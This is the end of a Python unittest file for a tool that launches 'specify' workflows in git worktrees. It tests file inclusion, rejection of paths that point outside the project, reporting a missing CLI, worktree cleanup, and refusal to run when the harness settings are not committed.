        report = self.project / ".specify" / "intake" / "bug.md"
        report.parent.mkdir(parents=True)
        report.write_text("# Bug report", encoding="utf-8")
        result = self.launch("run", "See .specify/intake/bug.md", "--name", "bug", "--include", ".specify/intake/bug.md")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        worktree = pathlib.Path(self.calls()[0]["cwd"])
        self.assertEqual((worktree / ".specify" / "intake" / "bug.md").read_text(encoding="utf-8"), "# Bug report")
        self.assertNotEqual(self.launch("run", "X", "--include", "../outside.md").returncode, 0)

    def test_missing_cli_is_reported_before_a_worktree_is_created(self):
        self.env["FULL_SPECKIT_SPECIFY"] = ""
        self.env["PATH"] = os.path.dirname(shutil.which("git"))
        result = self.launch("run", "Report", "--name", "report")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("'specify' is not on PATH", result.stderr)
        self.assertFalse((self.project.parent / "shop-worktrees").exists())

    def test_cleanup_removes_only_finished_merged_worktrees(self):
        for name in ("done", "paused", "edited"):
            self.assertEqual(self.launch("run", name, "--name", name).returncode, 0)
        trees = {pathlib.Path(call["cwd"]).name.split("-")[0]: pathlib.Path(call["cwd"]) for call in self.calls()}
        finished = trees["done"] / ".specify" / "workflows" / "runs" / "r0" / "state.json"
        finished.parent.mkdir(parents=True)
        finished.write_text(json.dumps({"status": "completed"}), encoding="utf-8")
        state = trees["paused"] / ".specify" / "workflows" / "runs" / "r1" / "state.json"
        state.parent.mkdir(parents=True)
        state.write_text(json.dumps({"status": "paused"}), encoding="utf-8")
        (trees["edited"] / "notes.txt").write_text("work in progress", encoding="utf-8")
        result = self.launch("cleanup")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertFalse(trees["done"].exists())
        self.assertTrue(trees["paused"].exists())
        self.assertTrue(trees["edited"].exists())
        self.assertIn("unfinished run r1 (paused)", result.stdout)
        self.assertIn("uncommitted changes", result.stdout)
        branches = subprocess.run(["git", "branch", "--list", "speckit/*"], cwd=self.project, capture_output=True, text=True).stdout
        self.assertNotIn("speckit/done-", branches)
        self.assertIn("speckit/paused-", branches)
        self.assertEqual(self.launch("cleanup", "--force").returncode, 0)
        self.assertFalse(trees["paused"].exists() or trees["edited"].exists())

    def test_uncommitted_install_is_refused_and_in_place_still_works(self):
        self.git("rm", "-q", "--cached", ".specify/harness/workflow-claude-settings.json")
        refused = self.launch("run", "X")
        self.assertNotEqual(refused.returncode, 0)
        self.assertIn("not committed", refused.stderr)
        self.assertEqual(self.launch("run", "X", "--in-place").returncode, 0)
        self.assertEqual(pathlib.Path(self.calls()[0]["cwd"]).resolve(), self.project)


if __name__ == "__main__":
    unittest.main()
